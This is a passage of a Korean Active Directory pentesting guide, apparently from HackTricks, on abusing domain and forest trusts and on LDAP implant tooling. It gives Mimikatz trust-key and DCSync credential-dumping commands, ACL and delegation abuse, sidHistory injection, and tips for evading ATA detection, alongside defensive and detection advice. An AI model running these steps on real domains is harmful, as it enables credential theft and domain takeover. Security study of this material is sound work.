도메인에서 외부 보안 주체를 찾으려면 **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** 을 확인하면 됩니다. 이러한 주체는 **외부 도메인/포리스트**의 사용자/그룹입니다.

**Bloodhound**에서 확인하거나 powerview를 사용할 수 있습니다.

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>자식에서 부모로 포리스트 권한 상승

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

도메인 신뢰 관계를 열거하는 다른 방법:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> 신뢰 키는 **2개**입니다. 하나는 _자식 --> 부모_ 용이고, 다른 하나는 _부모_ --> _자식_ 용입니다.\
> 현재 도메인에서 사용하는 키를 확인하려면 다음을 실행합니다.
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>SID 기록 주입

SID 기록 주입을 악용하여 자식/부모 도메인에서 엔터프라이즈 관리자 권한으로 상승합니다.


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>쓰기 가능한 Configuration NC 악용

Configuration Naming Context(NC)를 어떻게 악용할 수 있는지 이해하는 것은 중요합니다. Configuration NC는 Active Directory(AD) 환경에서 포리스트 전반의 구성 데이터를 저장하는 중앙 저장소 역할을 합니다. 이 데이터는 포리스트 내 모든 도메인 컨트롤러(DC)에 복제되며, 쓰기 가능한 DC는 Configuration NC의 쓰기 가능한 복사본을 유지합니다. 이를 악용하려면 **DC에서 SYSTEM 권한**이 있어야 하며, 가능하면 자식 DC에서 권한을 확보해야 합니다.

**GPO를 루트 DC 사이트에 연결**

Configuration NC의 Sites 컨테이너에는 AD 포리스트 내 도메인에 가입된 모든 컴퓨터의 사이트 정보가 포함됩니다. 공격자는 모든 DC에서 SYSTEM 권한으로 작업하여 GPO를 루트 DC 사이트에 연결할 수 있습니다. 이 작업을 통해 해당 사이트에 적용되는 정책을 조작하여 루트 도메인을 침해할 가능성이 있습니다.

자세한 내용은 [SID 필터링 우회](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)에 관한 연구를 살펴볼 수 있습니다.<sup>[[12]](#references)</sup> 자식 DC에서 사이트 링크를 설정하는 실용적인 방법은 [도메인 간 사이트 GPO 연결](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc)을 참조하세요.

**포리스트의 모든 gMSA 침해**

한 가지 공격 경로는 도메인 내의 권한 있는 gMSA를 표적으로 삼는 것입니다. gMSA 암호 계산에 필수적인 KDS 루트 키는 Configuration NC에 저장됩니다. 어떤 DC에서든 SYSTEM 권한이 있으면 KDS 루트 키에 접근해 포리스트 전체의 모든 gMSA 암호를 계산할 수 있습니다.

자세한 분석과 단계별 안내는 다음에서 확인할 수 있습니다:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

보완적인 위임 MSA 공격(BadSuccessor – 마이그레이션 특성 악용):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

추가 외부 연구 자료: [Golden gMSA Trust 공격](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**스키마 변경 공격**

이 방법을 사용하려면 새 권한 있는 AD 개체가 생성될 때까지 기다리는 인내심이 필요합니다. SYSTEM 권한을 가진 공격자는 AD 스키마를 수정해 모든 클래스에 대한 완전한 제어 권한을 임의의 사용자에게 부여할 수 있습니다. 이로 인해 새로 생성되는 AD 개체에 무단으로 접근하고 이를 제어할 수 있습니다.

자세한 내용은 [스키마 변경 신뢰 공격](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)에서 확인할 수 있습니다.<sup>[[14]](#references)</sup>

**ADCS ESC5를 통해 DA에서 EA로**

ADCS ESC5 취약점은 공개 키 기반 구조(PKI) 개체에 대한 제어 권한을 악용해 포리스트 내 모든 사용자로 인증할 수 있는 인증서 템플릿을 생성합니다. PKI 개체는 Configuration NC에 있으므로, 쓰기 가능한 자식 DC를 침해하면 ESC5 공격을 실행할 수 있습니다.

자세한 내용은 [ESC5를 통해 DA에서 EA로](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)에서 확인할 수 있습니다.<sup>[[15]](#references)</sup> ADCS가 없는 환경에서는 공격자가 필요한 구성 요소를 직접 설정할 수 있으며, 이는 [자식 도메인 관리자가 엔터프라이즈 관리자로 권한 상승](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)에서 설명한 바와 같습니다.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>외부 포리스트 도메인 - 단방향(인바운드) 또는 양방향

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

이 시나리오에서는 외부 도메인이 **사용자의 도메인을 신뢰**하므로 해당 도메인에 대해 **확정되지 않은 권한**을 갖게 됩니다. **사용자 도메인의 어떤 보안 주체가 외부 도메인에 대해 어떤 접근 권한을 갖는지** 파악한 뒤 이를 악용해야 합니다:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>외부 포리스트 도메인 - 단방향(아웃바운드)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

이 시나리오에서 **사용자의 도메인**은 **다른 도메인**의 보안 주체에게 일부 **권한**을 **신뢰**합니다.

그러나 **신뢰하는 도메인이 다른 도메인으로부터 신뢰를 받으면** , 신뢰받는 도메인은 **예측 가능한 이름**의 **사용자를 생성**하고, 그 사용자의 **암호로 신뢰받은 암호를 사용합니다**. 즉, **신뢰하는 도메인의 사용자 계정에 접근해 신뢰받는 도메인에 들어가** 해당 도메인을 열거하고 추가 권한 상승을 시도할 수 있습니다:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

신뢰받는 도메인을 침해하는 또 다른 방법은 도메인 간 신뢰 관계와 **반대 방향**으로 생성된 [**SQL 신뢰 링크**](abusing-ad-mssql.md#mssql-trusted-links)를 찾는 것입니다(흔한 경우는 아닙니다).

신뢰 도메인을 침해하는 또 다른 방법은 **신뢰 도메인의 사용자가 액세스할 수 있는** 시스템에서 **RDP** 로그인을 기다리는 것입니다. 그러면 공격자는 RDP 세션 프로세스에 코드를 삽입하고, 그곳에서 **피해자의 원본 도메인에 액세스**할 수 있습니다.\
또한 **피해자가 하드 드라이브를 마운트했다면**, 공격자는 **RDP 세션** 프로세스를 통해 하드 드라이브의 **시작 폴더**에 **백도어**를 저장할 수 있습니다. 이 기법을 **RDPInception**이라고 합니다.


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>도메인 트러스트 악용 완화

### <span class="translation-source-anchor" id="sid-filtering"></span>**SID 필터링:**

- 포리스트 간 트러스트에서 SID 기록 특성을 악용하는 공격의 위험은 SID 필터링을 통해 완화됩니다. SID 필터링은 모든 포리스트 간 트러스트에서 기본적으로 활성화되어 있습니다. 이는 Microsoft의 입장에 따라 도메인이 아닌 포리스트를 보안 경계로 간주하고 포리스트 내 트러스트는 안전하다는 가정에 기반합니다.
- 하지만 문제가 있습니다. SID 필터링은 애플리케이션과 사용자 액세스를 방해할 수 있어 때때로 비활성화되기도 합니다.

### <span class="translation-source-anchor" id="selective-authentication"></span>**선택적 인증:**

- 포리스트 간 트러스트에 선택적 인증을 적용하면 두 포리스트의 사용자가 자동으로 인증되지 않습니다. 대신 사용자가 트러스트하는 도메인이나 포리스트 내의 도메인 및 서버에 액세스하려면 명시적 권한이 필요합니다.
- 이러한 조치는 쓰기 가능한 Configuration Naming Context(NC) 악용이나 트러스트 계정 공격을 방지하지 못한다는 점에 유의해야 합니다.

[**ired.team에서 도메인 트러스트에 대해 자세히 알아보기**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>호스트 내 임플란트에서 LDAP 기반 AD 악용

[LDAP BOF Collection](https://github.com/P0142/LDAP-Bof-Collection)은 bloodyAD 스타일의 LDAP 기본 기능을 호스트 내 임플란트(예: Adaptix C2)에서 완전히 실행되는 x64 Beacon Object Files로 재구현합니다. 운영자는 `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`로 팩을 컴파일하고 `ldap.axs`를 로드한 다음, 비콘에서 `ldap <subcommand>`를 호출합니다. 모든 트래픽은 현재 로그온 보안 컨텍스트를 사용해 서명/봉인을 적용한 LDAP(389) 또는 자동 인증서 신뢰를 사용하는 LDAPS(636)를 통해 전송되므로, SOCKS 프록시나 디스크 아티팩트가 필요하지 않습니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>임플란트 측 LDAP 열거

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` 및 `get-groupmembers`는 짧은 이름이나 OU 경로를 전체 DN으로 확인하고 해당 객체를 덤프합니다.
- `get-object`, `get-attribute` 및 `get-domaininfo`는 임의의 특성(보안 설명자 포함)과 `rootDSE`의 포리스트/도메인 메타데이터를 가져옵니다.
- `get-uac`, `get-spn`, `get-delegation` 및 `get-rbcd`는 로스팅 대상, 위임 설정, 그리고 LDAP에서 바로 가져온 기존 [리소스 기반 제한 위임](resource-based-constrained-delegation.md) 설명자를 보여 줍니다.
- `get-acl` 및 `get-writable --detailed`은 DACL을 분석해 트러스티, 권한(GenericAll/WriteDACL/WriteOwner/특성 쓰기) 및 상속을 나열하여 ACL 권한 상승의 즉각적인 표적을 제공합니다.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>권한 상승 및 지속성을 위한 LDAP 쓰기 기본 기능

- 객체 생성 BOF(`add-user`, `add-computer`, `add-group`, `add-ou`)를 사용하면 OU 권한이 있는 곳에 새 보안 주체나 컴퓨터 계정을 배치할 수 있습니다. `add-groupmember`, `set-password`, `add-attribute` 및 `set-attribute`는 쓰기 속성 권한을 확인한 후 표적을 직접 탈취합니다.
- `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` 및 `add-dcsync`와 같은 ACL 중심 명령은 PowerShell/ADSI 아티팩트를 남기지 않고 모든 AD 객체의 WriteDACL/WriteOwner 권한을 암호 재설정, 그룹 멤버십 제어, 또는 DCSync 복제 권한으로 바꿉니다. `remove-*` 대응 명령은 삽입된 ACE를 정리합니다.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>위임, 로스팅 및 Kerberos 악용

- `add-spn`/`set-spn`을 사용하면 침해된 사용자를 즉시 Kerberoastable 상태로 만들 수 있습니다. `add-asreproastable`(UAC 전환)은 암호를 건드리지 않고 해당 사용자를 AS-REP 로스팅 대상으로 표시합니다.
- 위임 매크로(`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`)는 비콘에서 `msDS-AllowedToDelegateTo`, UAC 플래그 또는 `msDS-AllowedToActOnBehalfOfOtherIdentity`를 다시 작성하여, 제한형/무제한형/RBCD 공격 경로를 가능하게 하고 원격 PowerShell이나 RSAT를 사용할 필요를 없앱니다.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>sidHistory 주입, OU 이동 및 공격 표면 구성

- `add-sidhistory`는 제어 중인 주체의 SID 기록에 권한이 높은 SID를 주입하여([SID 기록 주입](sid-history-injection.md) 참조) LDAP/LDAPS만으로 은밀하게 액세스 권한을 상속하도록 합니다.
- `move-object`는 컴퓨터 또는 사용자의 DN/OU를 변경하므로, 공격자는 `set-password`, `add-groupmember` 또는 `add-spn`을 사용하기 전에 자산에 위임된 권한을 적용할 수 있습니다. 이동 권한 및 상속 검사는 [OU 이동 및 상속된 권한](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions)을 참조하세요.
- 범위를 엄격히 제한한 제거 명령(`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` 등)을 사용하면 운영자가 자격 증명이나 지속성을 확보한 뒤 빠르게 되돌릴 수 있어 텔레메트리를 최소화할 수 있습니다.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure 및 Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>일반적인 방어 방법

[**자격 증명을 보호하는 방법에 대해 자세히 알아보세요.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**자격 증명 보호를 위한 방어 조치**

- **도메인 관리자 제한**: 도메인 관리자는 도메인 컨트롤러에만 로그인할 수 있도록 하고, 다른 호스트에서는 사용하지 않는 것이 좋습니다.
- **서비스 계정 권한**: 보안을 유지하려면 서비스를 도메인 관리자(DA) 권한으로 실행하지 않아야 합니다.
- **일시적 권한 제한**: DA 권한이 필요한 작업은 권한 사용 시간을 제한해야 합니다. 다음과 같은 방법으로 이를 실현할 수 있습니다. `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **LDAP 릴레이 완화**: 이벤트 ID 2889/3074/3075를 감사한 다음 DC/클라이언트에서 LDAP 서명과 LDAPS 채널 바인딩을 적용하여 LDAP MITM/릴레이 시도를 차단합니다.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Impacket 활동의 프로토콜 수준 지문 식별

일반적인 AD 공격 기법을 탐지하려면 이름이 변경된 바이너리, 서비스 이름, 임시 배치 파일 또는 출력 경로처럼 **운영자가 제어하는 흔적에만 의존하지 마세요** . 정상적인 Windows 클라이언트가 [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC 및 WMI 트래픽을 생성하는 방식을 기준선으로 삼은 뒤, 운영자가 `psexec.py`를 편집한 이후에도 남아 있는 **구현상의 특징**을 찾아보세요. `wmiexec.py`, `dcomexec.py`, `atexec.py` 또는 `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **신뢰도가 높은 독립형 후보** (자체 기준선과 대조해 검증한 후):
  - `auth_context_id = 79231 + ctx_id`를 사용하는 인증된 DCE/RPC
  - `0xff`로 채워진 DCE/RPC 인증 패딩
  - SPNEGO `mechToken`에 원시 Kerberos `AP-REQ`를 직접 넣는 LDAP Kerberos 바인드
  - ASCII처럼 보이는 `ClientGuid` 값을 사용하는 SMB2/3 협상 요청
  - 비표준 네임스페이스 `//./root/cimv2`를 사용하는 WMI `IWbemLevel1Login::NTLMLogin`
  - 하드코딩된 Kerberos 논스 값
- **상관관계 분석/점수 산정 기능으로 활용하는 것이 더 적합함**:
  - 희소하거나 중복된 Kerberos etype 목록, 비정상적이거나 누락된 `PA-DATA`, 또는 기본 Windows와 다른 순서의 TGS-REQ etype
  - 버전 정보가 누락된 NTLM Type 1 메시지 또는 호스트 이름이 null인 Type 3 메시지
  - SPNEGO 대신 DCE/RPC에 실린 원시 NTLMSSP, DCE/RPC 검증 트레일러 누락, 또는 SPNEGO/Kerberos OID 불일치
  - 동일한 호스트/사용자/세션/시간대에서 이러한 특성이 여러 개 함께 나타나는 경우, 약한 단일 필드보다 훨씬 강력한 근거가 됨
- **독립 경보가 아닌 보강 정보로 사용**:
  - 기본 파일 이름, 출력 경로, 무작위 서비스 이름, 임시 배치 파일 이름, 기본 컴퓨터 계정 이름, 도구별 HTTP/WebDAV/RDP/MSSQL 문자열
  - 운영자가 쉽게 변경할 수 있으므로, 프로토콜 간 클러스터가 의심스러운 이유를 설명하는 데 사용하는 것이 가장 적합함
- **운영 참고 사항**:
  - 이 신호 중 일부를 확인하려면 복호화된 트래픽, [PCAP/Zeek 파싱](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW 또는 서비스 측 가시성이 필요함
  - 경보로 승격하기 전에 Samba/Linux 클라이언트, 어플라이언스 및 레거시 소프트웨어를 대상으로 검증하세요
  - 기준선에 대한 신뢰도를 높여 가면서 탐지 항목을 보강 정보 -> 헌팅 -> 경보 순으로 승격하세요

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**기만 기법 구현**

- 기만 기법을 구현하려면 만료되지 않는 암호를 사용하거나 위임용 신뢰로 표시하는 등의 특징을 가진 미끼 사용자 또는 컴퓨터 같은 함정을 설치합니다. 구체적인 접근 방법에는 특정 권한을 가진 사용자를 만들거나 이들을 높은 권한의 그룹에 추가하는 것이 포함됩니다.<sup>[[2]](#references)</sup>
- 실용적인 예로 다음과 같은 도구를 사용할 수 있습니다: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- 기만 기법 배포에 관한 자세한 내용은 [GitHub의 Deploy-Deception](https://github.com/samratashok/Deploy-Deception)에서 확인할 수 있습니다.

### <span class="translation-source-anchor" id="identifying-deception"></span>**기만 기법 식별**

- **사용자 개체**: 의심스러운 징후로는 이례적인 ObjectSID, 드문 로그온, 생성 날짜, 낮은 잘못된 암호 입력 횟수 등이 있습니다.
- **일반적인 징후**: 잠재적인 미끼 개체의 속성을 실제 개체의 속성과 비교하면 불일치를 발견할 수 있습니다. [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster)와 같은 도구는 이러한 기만 요소를 식별하는 데 도움이 됩니다.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**탐지 시스템 우회**

- **Microsoft ATA 탐지 우회**:
  - **사용자 열거**: ATA 탐지를 피하기 위해 도메인 컨트롤러에서 세션 열거를 방지합니다.
  - **티켓 가장**: 티켓 생성에 **aes** 키를 사용하면 NTLM으로 다운그레이드하지 않아 탐지를 피하는 데 도움이 됩니다.
  - **DCSync 공격**: ATA 탐지를 피하려면 도메인 컨트롤러가 아닌 곳에서 실행하는 것이 좋습니다. 도메인 컨트롤러에서 직접 실행하면 경고가 발생합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [도메인 트러스트 공격 가이드](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Active Directory에서 기만을 위한 트러스트 위조](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [도메인 관리자에서 엔터프라이즈 관리자로](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP BOF 컬렉션 – Active Directory 악용을 위한 메모리 내 LDAP 툴킷](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! NTLM 해시를 워드리스트로 무기화하기](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF(NetExec AD Lab) – 해적](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Impacket 분석](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Netlogon을 통해 Active Directory 계정 탈취하기](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - CVE-2020-1472와 관련된 Netlogon 보안 채널 연결 변경 사항 관리 방법](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [잊힌 Null 세션과 MS-RPC 인터페이스 탐구](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [도메인 간 보안 경계로서의 SID 필터? (4부) - SID 필터링 우회 연구](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [도메인 간 보안 경계로서의 SID 필터? (5부) - Golden GMSA 트러스트 공격 - 자식 도메인에서 부모 도메인으로](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [도메인 간 보안 경계로서의 SID 필터? (6부) - 스키마 변경 트러스트 공격 - 자식 도메인에서 부모 도메인으로](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [ESC5를 사용해 DA에서 EA로](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [AD CS를 악용해 5분 만에 자식 도메인 관리자에서 엔터프라이즈 관리자로 권한 상승하기: 후속 글](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [숨겨둔 ACE: Active Directory DACL 백도어 설계](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [NetExec pre2k 모듈 소스](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - msDS-GroupMSAMembership 특성](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB 해적](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
